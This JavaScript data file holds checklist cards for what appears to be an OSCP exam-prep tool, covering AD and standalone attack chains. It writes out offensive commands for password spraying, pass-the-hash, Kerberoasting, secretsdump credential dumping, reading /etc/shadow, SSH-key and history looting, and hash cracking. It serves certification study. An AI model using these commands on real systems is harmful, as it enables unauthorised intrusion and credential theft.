/* ============================================================================
   custom-methodology.js — YOUR OWN CHECKLISTS
   ============================================================================ */

window.CUSTOM_PHASES = [

  // ── OSCP FLOW ─────────────────────────────────────────────────────
  // The chain on one card, then one card per step underneath. Detail
  // lives in the Standalone and AD Set tabs.
  {
    title: "OSCP Flow",
    groups: [
      {
        label: "AD set",
        items: [
          { text: "AD · The chain", p: "HIGH", flow: {"title": "AD attack chain", "sub": "Generic PEN-200 exam-style flow, not a guaranteed sequence", "steps": [{"t": "1. Start with low-privilege AD credentials", "s": "Domain user: username + password"}, {"t": "2. Enumerate the domain", "s": "Users, groups, shares, permissions, accessible machines"}, {"t": "3. Gain access to Box 1", "s": "Use credentials, permissions or a vulnerability"}, {"t": "4. Privilege escalation on Box 1", "s": "Low privilege → Local Administrator / SYSTEM, if needed"}, {"t": "5. Loot Box 1", "s": "Credentials, hashes, scripts, configuration files, access rights"}, {"t": "6. Move to Box 2", "s": "Validate new credentials → Gain access → Enumerate"}, {"t": "7. Privilege escalation and loot Box 2", "s": "Escalate if needed → Discover new credentials or AD privileges"}, {"t": "8. Pivot or move to Box 3", "s": "Set up a network pivot only if the next host is unreachable directly"}, {"t": "9. Repeat: Enumerate → Escalate → Loot → Move", "s": "Follow the next available machine or domain-permission attack path"}, {"t": "10. Domain objective", "s": "Obtain the required domain-level access and capture exam proof"}], "memorise": "Low-priv AD creds → Enumerate → Box 1 → PrivEsc → Loot → New creds → Box 2 → PrivEsc → Loot → Pivot if required → Box 3 → Domain compromise"} },
          { text: "AD 1 · Start with low-privilege AD credentials", p: "HIGH", note: "Domain user: username + password", commands: [{"cmd": "nxc smb $SUBNET -u 'user' -p 'password'", "explanation": "Which hosts accept the cred. Dead everywhere → the \"Unauthenticated enumeration — fallback only\" card on AD Set: 1 Breach"}] },
          { text: "AD 2 · Enumerate the domain", p: "HIGH", note: "Users, groups, shares, permissions, accessible machines", commands: [{"cmd": "dctime $DC_IP bloodhound-python -d domain.local -u 'user' -p 'password' -ns $DC_IP -c All --zip", "explanation": "After the pivot reaches the DC, collect once, mark the user owned, read the shortest paths"}] },
          { text: "AD 3 · Gain access to Box 1", p: "HIGH", note: "Use credentials, permissions or a vulnerability" },
          { text: "AD 4 · Privilege escalation on Box 1", p: "HIGH", note: "Low privilege → Local Administrator / SYSTEM, if needed" },
          { text: "AD 5 · Loot Box 1", p: "HIGH", note: "Credentials, hashes, scripts, configuration files, access rights" },
          { text: "AD 6 · Move to Box 2", p: "HIGH", note: "Validate new credentials → Gain access → Enumerate" },
          { text: "AD 7 · Privilege escalation and loot Box 2", p: "HIGH", note: "Escalate if needed → Discover new credentials or AD privileges" },
          { text: "AD 8 · Pivot or move to Box 3", p: "HIGH", note: "Set up a network pivot only if the next host is unreachable directly" },
          { text: "AD 9 · Repeat: Enumerate → Escalate → Loot → Move", p: "HIGH", note: "Follow the next available machine or domain-permission attack path" },
          { text: "AD 10 · Domain objective", p: "HIGH", note: "Obtain the required domain-level access and capture exam proof" }
        ]
      },
      {
        label: "Standalone",
        items: [
          { text: "SA · The chain", p: "HIGH", flow: {"title": "Standalone chain", "sub": "One box, start to proof", "steps": [{"t": "1. Recon", "s": "Full TCP, top UDP, targeted service scans"}, {"t": "2. Enumerate every service", "s": "Versions, anonymous access, content, vhosts"}, {"t": "3. Triage", "s": "Rank by evidence, pick ONE surface, set a stop time"}, {"t": "4. Exploit → foothold", "s": "Stabilise the shell, capture local.txt"}, {"t": "5. Privilege escalation", "s": "Awareness → cred hunt → linpeas / winPEAS → vectors"}, {"t": "6. Proof + loot", "s": "proof.txt, hashes, history, configs"}, {"t": "7. Spray new creds → re-run triage", "s": "Then move to the next box"}], "memorise": "Recon → Enumerate → Triage → Foothold → local.txt → PrivEsc → proof.txt → Loot → Spray → Next box"} },
          { text: "SA 1 · Recon", p: "HIGH", note: "Full TCP, top UDP, targeted service scans" },
          { text: "SA 2 · Enumerate every service", p: "HIGH", note: "Versions, anonymous access, content, vhosts" },
          { text: "SA 3 · Triage", p: "HIGH", note: "Rank by evidence, pick ONE surface, set a stop time" },
          { text: "SA 4 · Exploit → foothold", p: "HIGH", note: "Stabilise the shell, capture local.txt" },
          { text: "SA 5 · Privilege escalation", p: "HIGH", note: "Awareness → cred hunt → linpeas / winPEAS → vectors" },
          { text: "SA 6 · Proof + loot", p: "HIGH", note: "proof.txt, hashes, history, configs" },
          { text: "SA 7 · Spray new creds → re-run triage", p: "HIGH", note: "Then move to the next box" }
        ]
      }
    ]
  },

  // ---- Pre-flight ----
  {
    title: "Pre-flight",
    groups: [
      {
        label: "Before the clock starts",
        items: [
          { text: "VPN up, tun0 IP noted in the Workbook", p: "HIGH" },
          { text: "Terminal logging on (script -a), tmux session started", p: "HIGH" },
          { text: "Per-machine folders created for scans, loot and screenshots", p: "MED" },
          {
            text: "Confirm every target responds before touching anything",
            p: "HIGH",
            commands: [
              { cmd: "for ip in $IP; do ping -c1 -W1 $ip >/dev/null && echo \"$ip up\"; done",
                explanation: "Quick liveness sweep across the targets you were given" }
            ]
          }
        ]
      }
    ]
  }

  // ── I GOT SOMETHING — NOW WHAT? ──────────────────────────────────
  // Decision tree: match what you have to the next action
  ,{
    title: "I got something — now what?",
    groups: [
      {
        label: "I got a PASSWORD (plaintext)",
        items: [
          {
            text: "Spray it against EVERY machine with nxc — all protocols",
            p: "HIGH",
            commands: [
              { cmd: "nxc smb $SUBNET -u 'user' -p 'password' --continue-on-success",
                explanation: "SMB spray — look for (Pwn3d!) = local admin" },
              { cmd: "nxc winrm $SUBNET -u 'user' -p 'password' --continue-on-success",
                explanation: "WinRM spray — if Pwn3d! → evil-winrm for a shell" },
              { cmd: "nxc ssh $SUBNET -u 'user' -p 'password' --continue-on-success",
                explanation: "SSH spray — hits Linux boxes" },
              { cmd: "nxc ldap $DC_IP -u 'user' -p 'password'",
                explanation: "LDAP auth check — confirms domain cred is valid" }
            ]
          },
          {
            text: "Store in Atlas Loot → set as active cred → commands auto-fill",
            p: "HIGH"
          },
          {
            text: "Try password variations: Password1 → Password2, P@ssword1, etc.",
            p: "MED"
          },
          {
            text: "If Pwn3d! on SMB → go to Windows Post-Exploitation tab",
            p: "HIGH"
          },
          {
            text: "If SSH works → log in, grab shadow, check for more creds → Linux Post-Exploitation tab",
            p: "HIGH"
          }
        ]
      },
      {
        label: "I got an NTLM HASH (32 hex chars)",
        items: [
          {
            text: "PtH spray — NTLM hashes work directly, no cracking needed",
            p: "HIGH",
            commands: [
              { cmd: "nxc smb $SUBNET -u 'user' -H 'NTHASH' --continue-on-success",
                explanation: "SMB pass-the-hash — look for (Pwn3d!)" },
              { cmd: "nxc winrm $SUBNET -u 'user' -H 'NTHASH' --continue-on-success",
                explanation: "WinRM PtH — if Pwn3d! → evil-winrm -i $IP -u user -H 'hash'" },
              { cmd: "impacket-psexec 'domain.local/user@$IP' -hashes ':NTHASH'",
                explanation: "SYSTEM shell via PtH — use ./ instead of domain.local/ for local accounts" }
            ]
          },
          {
            text: "Also try cracking it — might reveal a password reused elsewhere",
            p: "MED",
            commands: [
              { cmd: "hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt",
                explanation: "NTLM = hashcat mode 1000. Step 1: straight rockyou" },
              { cmd: "hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O",
                explanation: "Step 2: rockyou + hashcat's shipped best66.rule" },
              { cmd: "hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule -O",
                explanation: "Step 3, the last rung: rockyou-30000. Exhausted = per OffSec, not the intended route - pass the hash instead" },
              { cmd: "john --format=NT hash.txt --wordlist=/usr/share/wordlists/rockyou.txt",
                explanation: "john format = NT" }
            ]
          },
          {
            text: "LM:NT pair? Strip the LM half — only the NT hash matters",
            p: "MED"
          },
          {
            text: "Store in Loot as 'ntlm' type → commands auto-convert -p to -H",
            p: "HIGH"
          }
        ]
      },
      {
        label: "I got a DOMAIN CREDENTIAL",
        items: [
          {
            text: "Run BloodHound collection immediately",
            p: "HIGH",
            commands: [
              { cmd: "dctime $DC_IP bloodhound-python -u 'user' -p 'password' -d domain.local -ns $DC_IP -c All",
                explanation: "Collect everything — ACLs, sessions, group memberships" }
            ]
          },
          {
            text: "Spray across all domain machines → AD Set: 6 Spray & Paths",
            p: "HIGH"
          },
          {
            text: "Kerberoast — find service accounts with crackable hashes",
            p: "HIGH",
            commands: [
              { cmd: "dctime $DC_IP impacket-GetUserSPNs domain.local/user:'password' -dc-ip $DC_IP -request",
                explanation: "Kerberoast — crack the TGS tickets offline" }
            ]
          },
          {
            text: "AS-REP Roast — find accounts with no pre-auth",
            p: "HIGH",
            commands: [
              { cmd: "dctime $DC_IP impacket-GetNPUsers domain.local/user:'password' -dc-ip $DC_IP -request",
                explanation: "AS-REP roast — look for accounts without Kerberos pre-auth" }
            ]
          },
          {
            text: "Check BloodHound for shortest path to DA → AD Set: 9 Domain Takeover",
            p: "HIGH"
          },
          {
            text: "Enumerate shares — might find passwords/configs/scripts",
            p: "MED",
            commands: [
              { cmd: "nxc smb $DC_IP -u 'user' -p 'password' --shares",
                explanation: "List readable shares — check SYSVOL, NETLOGON, custom shares" }
            ]
          }
        ]
      },
      {
        label: "I got LOCAL ADMIN / SYSTEM on a Windows box",
        items: [
          {
            text: "Dump everything — SAM, LSA, in-memory creds",
            p: "HIGH",
            commands: [
              { cmd: "impacket-secretsdump ./user:'password'@$IP",
                explanation: "SAM + LSA + DCC2 — use ./ for local admin creds" },
              { cmd: "impacket-secretsdump domain.local/user:'password'@$IP",
                explanation: "Same dump but with domain creds — also gets cached domain creds" }
            ]
          },
          {
            text: "Run mimikatz from SYSTEM shell → logonpasswords + SAM",
            p: "HIGH"
          },
          {
            text: "Check if domain-joined: systeminfo | findstr domain",
            p: "HIGH"
          },
          {
            text: "Every hash/password found → back to top of this list → spray again",
            p: "HIGH"
          },
          {
            text: "Screenshot proof.txt: type C:\\Users\\Administrator\\Desktop\\proof.txt",
            p: "HIGH"
          },
          {
            text: "Screenshot ipconfig /all and whoami /all for the report",
            p: "HIGH"
          }
        ]
      },
      {
        label: "I got ROOT on a Linux box",
        items: [
          {
            text: "Grab shadow hashes and crack them",
            p: "HIGH",
            commands: [
              { cmd: "cat /etc/shadow",
                explanation: "Copy the hashes — crack offline" },
              { cmd: "unshadow /etc/passwd /etc/shadow > unshadowed.txt && john unshadowed.txt --wordlist=/usr/share/wordlists/rockyou.txt",
                explanation: "Crack shadow hashes" }
            ]
          },
          {
            text: "Hunt for SSH keys, .bash_history, config files with passwords",
            p: "HIGH",
            commands: [
              { cmd: "find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null",
                explanation: "SSH private keys — try against other machines" },
              { cmd: "cat /home/*/.bash_history 2>/dev/null | grep -i 'pass\\|ssh\\|mysql'",
                explanation: "History files leak passwords and connections" }
            ]
          },
          {
            text: "Check for domain connectivity: cat /etc/krb5.conf, /etc/resolv.conf",
            p: "MED"
          },
          {
            text: "Every password/key found → back to top → spray/try on other boxes",
            p: "HIGH"
          },
          {
            text: "Screenshot proof.txt: cat /root/proof.txt",
            p: "HIGH"
          },
          {
            text: "Screenshot id, hostname, ip a for the report",
            p: "HIGH"
          }
        ]
      },
      {
        label: "I got a CRACKABLE HASH (DCC2, Kerberoast, AS-REP, shadow, Net-NTLMv2)",
        items: [
          {
            text: "Identify the hash type → hashid2 or check Hash Formats Reference tab",
            p: "HIGH",
            commands: [
              { cmd: "hashid2 '<hash_value>'",
                explanation: "OSCP-focused hash ID — gives ready-to-paste crack commands" }
            ]
          },
          {
            text: "Crack it — the OffSec ladder: rockyou, then best66, then rockyou-30000",
            p: "HIGH",
            commands: [
              { cmd: "hashcat -m <MODE> hash.txt /usr/share/wordlists/rockyou.txt",
                explanation: "Step 1. hashid2 tells you the -m mode. Common: 1000=NTLM, 5600=NTLMv2, 13100=Kerberoast, 18200=AS-REP, 1800=shadow" },
              { cmd: "hashcat -m <MODE> hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O",
                explanation: "Step 2: rockyou + hashcat's shipped best66.rule" },
              { cmd: "hashcat -m <MODE> hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule -O",
                explanation: "Step 3, the last rung. Per OffSec, exam hashes crack with rockyou + shipped rules - exhausted here means re-examine the attack path" }
            ]
          },
          {
            text: "If it cracks → plaintext password → back to 'I got a PASSWORD' above",
            p: "HIGH"
          },
          {
            text: "Net-NTLMv2 can also be RELAYED if SMB signing is off → ntlmrelayx",
            p: "MED",
            commands: [
              { cmd: "nxc smb $SUBNET --gen-relay-list nosigning.txt",
                explanation: "Find machines with SMB signing off — relay targets" }
            ]
          }
        ]
      },
      {
        label: "I got NOTHING — stuck",
        items: [
          {
            text: "Re-scan: did you miss a port? Run full TCP + top UDP",
            p: "HIGH",
            commands: [
              { cmd: "nmap -p- -sT --min-rate 5000 $IP -oN all-tcp.txt",
                explanation: "Full TCP — you might have missed a high port" },
              { cmd: "sudo nmap -sU --top-ports 50 $IP -oN top-udp.txt",
                explanation: "Top UDP — SNMP (161), TFTP (69), NFS (2049)" }
            ]
          },
          {
            text: "Re-enumerate: bigger wordlist for dirs, vhosts, subdomains",
            p: "HIGH",
            commands: [
              { cmd: "feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt -x php,asp,aspx,txt,bak",
                explanation: "Bigger wordlist + extensions" },
              { cmd: "gobuster vhost -u http://$IP -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain",
                explanation: "Virtual host discovery" }
            ]
          },
          {
            text: "Check Exam Strategy tab → I'm stuck emergency checklist",
            p: "HIGH"
          },
          {
            text: "Try default creds on every login: admin:admin, admin:password, sa:sa",
            p: "MED"
          },
          {
            text: "Read EVERY piece of source code / page content — grep for comments, paths, creds",
            p: "MED"
          },
          {
            text: "Move to another machine — come back fresh in 30 mins",
            p: "MED"
          }
        ]
      }
    ]
  }

  // ---- Marksploit ----
  ,{
    title: "Marksploit",
    groups: [
      {
        label: "Setup",
        items: [
          {
            text: "Install NetExec (provides the nxc binary Marksploit drives)",
            p: "HIGH",
            commands: [
              { cmd: "sudo apt install -y netexec",
                explanation: "NetExec is NOT on PyPI as 'netexec' — on Kali it's an apt package. Marksploit shells out to nxc for every protocol, so no nxc = no Marksploit" },
              { cmd: "nxc --version",
                explanation: "Confirm the nxc binary is on PATH" },
              { cmd: "sudo git clone https://github.com/SoulReap3r/Marksploit.git /opt/Marksploit && printf '#!/usr/bin/env bash\\nexec python3 /opt/Marksploit/Marksploit.py \"$@\"\\n' | sudo tee /usr/local/bin/marksploit >/dev/null && sudo chmod +x /usr/local/bin/marksploit",
                explanation: "One-time install: clone to /opt and drop a wrapper in /usr/local/bin so 'marksploit' runs from any directory" },
              { cmd: "marksploit -h",
                explanation: "Confirm the global command works and skim the current flags" }
            ],
            links: [
              { label: "Marksploit (GitHub)", url: "https://github.com/SoulReap3r/Marksploit" }
            ]
          }
        ]
      },
      {
        label: "Validate a found credential (every protocol at once)",
        items: [
          {
            text: "Test one cred against a single target across SMB/WinRM/SSH/LDAP/RDP/WMI/MSSQL/FTP/VNC/NFS",
            p: "HIGH",
            commands: [
              { cmd: "marksploit -t $IP -u 'user' -p 'password' --auto-enum",
                explanation: "One cred, all protocols. --auto-enum runs nxc --shares where anon/guest works. Watch for Pwn3d! = local admin → go psexec/wmiexec for a SYSTEM shell" },
              { cmd: "marksploit -t $IP -u 'user' -H 'NTLM_HASH' --auto-enum",
                explanation: "Pass-the-hash form (-H) once you've dumped an NT hash instead of a plaintext password" }
            ]
          }
        ]
      },
      {
        label: "Spray across the subnet (lockout-safe)",
        items: [
          {
            text: "Spray one cred set across the whole network, one credential per round",
            p: "HIGH",
            commands: [
              { cmd: "marksploit -t $SUBNET -u 'user' -p 'password' --spray --spray-delay 5 --auto-enum",
                explanation: "Spray the vault: one cred per round across the whole /24 ($SUBNET auto-fills from your target) so you don't trip AD lockout. --spray-delay adds seconds between rounds. Hash creds render with -H automatically" },
              { cmd: "marksploit -t $SUBNET -u users.txt -p passwords.txt --spray --spray-delay 10",
                explanation: "File-based spray from wordlists. Marksploit warns if >3 creds are queued without --spray — always spray in AD" }
            ]
          }
        ]
      },
      {
        label: "Capture results + auto-generate follow-ups",
        items: [
          {
            text: "Save hits and emit a ready-to-run bash script of next steps",
            p: "MED",
            commands: [
              { cmd: "marksploit -t $IP -u 'user' -p 'password' --creds-file creds.tsv --json-output results.json --script followup.sh",
                explanation: "--script writes a chmod +x bash file wiring up secretsdump / evil-winrm / bloodhound-python / psexec against exactly what succeeded. Review it before running — it's enumeration-mindset but the follow-ups it suggests are exploit tools" },
              { cmd: "cat followup.sh",
                explanation: "ALWAYS read the generated script before executing — know what each suggested command does on the exam" }
            ]
          }
        ]
      }
    ]
  }

];
